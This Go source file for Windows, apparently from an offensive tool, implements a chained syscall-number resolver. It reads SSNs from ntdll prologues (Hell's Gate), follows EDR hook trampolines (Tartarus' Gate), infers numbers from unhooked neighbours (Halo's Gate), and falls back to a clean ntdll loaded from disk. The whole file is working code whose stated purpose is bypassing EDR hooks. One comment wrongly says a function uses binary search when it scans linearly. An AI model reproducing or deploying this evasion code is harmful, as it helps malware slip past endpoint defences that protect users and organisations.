//go:build windows

package syscall

import (
	"fmt"
	"sort"
	"strings"
	"unsafe"
)

// ChainSSNResolver resolves syscall service numbers using a layered fallback strategy.
//
// Priority:
//  1. Hell's Gate  — read SSN directly from ntdll prologue (fastest, fails if hooked)
//  2. Tartarus' Gate — follow EDR jmp trampoline to recover SSN
//  3. Halo's Gate — infer SSN from unhooked neighbors (SSN is sequential)
//  4. Disk ntdll — load clean ntdll.dll from disk and re-parse
type ChainSSNResolver struct {
	// In-memory ntdll exports
	memExports []exportEntry
	// Clean disk ntdll exports
	diskExports []exportEntry
	// Cache: function name → SSN
	cache map[string]uint16
}

// NewChainSSNResolver creates a resolver from the in-memory ntdll.
// Optionally loads a clean copy from disk for fallback.
func NewChainSSNResolver() (*ChainSSNResolver, error) {
	r := &ChainSSNResolver{
		cache: make(map[string]uint16),
	}

	// Get in-memory ntdll base
	base, err := getNtdllBase()
	if err != nil {
		return nil, fmt.Errorf("get ntdll base: %w", err)
	}

	// Parse in-memory exports
	r.memExports, err = parseExports(base)
	if err != nil {
		return nil, fmt.Errorf("parse memory exports: %w", err)
	}

	// Sort by address for Halo's Gate neighbor search
	sort.Slice(r.memExports, func(i, j int) bool {
		return r.memExports[i].Addr < r.memExports[j].Addr
	})

	// Load clean disk copy as fallback
	diskBase, _, err := mapNtdll()
	if err == nil {
		r.diskExports, _ = parseExports(diskBase)
		if r.diskExports != nil {
			sort.Slice(r.diskExports, func(i, j int) bool {
				return r.diskExports[i].Addr < r.diskExports[j].Addr
			})
		}
	}

	return r, nil
}

// ResolveSSN resolves the SSN for a given Nt* function name.
// Uses the chain resolver: Hell's Gate → Tartarus' → Halo's → disk ntdll.
func (r *ChainSSNResolver) ResolveSSN(funcName string) (uint16, error) {
	// Check cache
	if ssn, ok := r.cache[funcName]; ok {
		return ssn, nil
	}

	// Find the function in memory exports
	idx := r.findExport(r.memExports, funcName)
	if idx < 0 {
		return 0, fmt.Errorf("%s: %w", funcName, ErrSSNNotFound)
	}

	entry := r.memExports[idx]

	// 1. Hell's Gate: try to read SSN directly
	ssn, err := hellsgate(entry.Addr)
	if err == nil {
		r.cache[funcName] = ssn
		return ssn, nil
	}

	// 2. Tartarus' Gate: follow jmp trampoline
	ssn, err = tartarusgate(entry.Addr)
	if err == nil {
		r.cache[funcName] = ssn
		return ssn, nil
	}

	// 3. Halo's Gate: infer from neighbors
	ssn, err = halosgate(r.memExports, idx)
	if err == nil {
		r.cache[funcName] = ssn
		return ssn, nil
	}

	// 4. Disk ntdll fallback
	if r.diskExports != nil {
		diskIdx := r.findExport(r.diskExports, funcName)
		if diskIdx >= 0 {
			ssn, err = hellsgate(r.diskExports[diskIdx].Addr)
			if err == nil {
				r.cache[funcName] = ssn
				return ssn, nil
			}
		}
	}

	return 0, fmt.Errorf("%s: all resolution methods failed", funcName)
}

// findExport finds an export by name using binary search (sorted by name).
func (r *ChainSSNResolver) findExport(exports []exportEntry, name string) int {
	for i, e := range exports {
		if strings.EqualFold(e.Name, name) {
			return i
		}
	}
	return -1
}

// hellsgate reads the SSN directly from the function prologue.
// Expects: 4c 8b d1         mov r10, rcx
//
//	b8 XX XX 00 00   mov eax, SSN
//
// Returns error if the prologue doesn't match (function is hooked).
func hellsgate(addr uintptr) (uint16, error) {
	// Read first 8 bytes of the function
	b0 := *(*byte)(unsafe.Pointer(addr))
	b1 := *(*byte)(unsafe.Pointer(addr + 1))
	b4 := *(*byte)(unsafe.Pointer(addr + 4))
	b5 := *(*byte)(unsafe.Pointer(addr + 5))
	b6 := *(*byte)(unsafe.Pointer(addr + 6))
	b7 := *(*byte)(unsafe.Pointer(addr + 7))

	// Check for: mov r10, rcx (4c 8b d1) + mov eax, SSN (b8 XX XX 00 00)
	if b0 == 0x4c && b1 == 0x8b && b4 == 0xb8 && b7 == 0x00 {
		ssn := uint16(b5) | uint16(b6)<<8
		if ssn > 0 {
			return ssn, nil
		}
	}
	return 0, fmt.Errorf("hellsgate: prologue mismatch at 0x%x", addr)
}

// tartarusgate follows an EDR jmp/hook trampoline to recover the SSN.
// Handles: jmp rel32 (E9 XX XX XX XX) and jmp rel8 (EB XX)
func tartarusgate(addr uintptr) (uint16, error) {
	b0 := *(*byte)(unsafe.Pointer(addr))

	if b0 == 0xE9 {
		// jmp rel32: follow the jump to the trampoline
		rel32 := *(*int32)(unsafe.Pointer(addr + 1))
		trampoline := addr + 5 + uintptr(rel32)

		// Try to read SSN from the trampoline
		ssn, err := hellsgate(trampoline)
		if err == nil {
			return ssn, nil
		}

		// The trampoline might have: mov r10, rcx; mov eax, SSN; jmp back
		// Scan forward a few bytes for the mov eax pattern
		for i := uintptr(0); i < 32; i++ {
			b := *(*byte)(unsafe.Pointer(trampoline + i))
			if b == 0xb8 {
				b1 := *(*byte)(unsafe.Pointer(trampoline + i + 3))
				b2 := *(*byte)(unsafe.Pointer(trampoline + i + 4))
				if b2 == 0x00 {
					ssn = uint16(*(*byte)(unsafe.Pointer(trampoline + i + 1)))
					ssn |= uint16(*(*byte)(unsafe.Pointer(trampoline + i + 2))) << 8
					if ssn > 0 {
						return ssn, nil
					}
				}
				_ = b1
			}
		}
	}

	if b0 == 0xEB {
		// jmp rel8: short jump
		rel8 := int8(*(*byte)(unsafe.Pointer(addr + 1)))
		trampoline := addr + 2 + uintptr(rel8)
		return hellsgate(trampoline)
	}

	return 0, fmt.Errorf("tartarusgate: no jmp at 0x%x", addr)
}

// halosgate infers the SSN from an unhooked neighbor function.
// SSNs are sequential in ntdll, so if neighbor N has SSN S,
// then target has SSN S ± distance.
func halosgate(exports []exportEntry, targetIdx int) (uint16, error) {
	if targetIdx < 0 || targetIdx >= len(exports) {
		return 0, fmt.Errorf("halosgate: invalid index %d", targetIdx)
	}

	// Try neighbors above and below
	for offset := 1; offset < 500; offset++ {
		// Try above
		if targetIdx-offset >= 0 {
			neighbor := exports[targetIdx-offset]
			ssn, err := hellsgate(neighbor.Addr)
			if err == nil {
				// SSN of target = SSN of neighbor + offset
				return ssn + uint16(offset), nil
			}
		}
		// Try below
		if targetIdx+offset < len(exports) {
			neighbor := exports[targetIdx+offset]
			ssn, err := hellsgate(neighbor.Addr)
			if err == nil {
				// SSN of target = SSN of neighbor - offset
				if ssn >= uint16(offset) {
					return ssn - uint16(offset), nil
				}
			}
		}
	}

	return 0, fmt.Errorf("halosgate: no unhooked neighbor found")
}
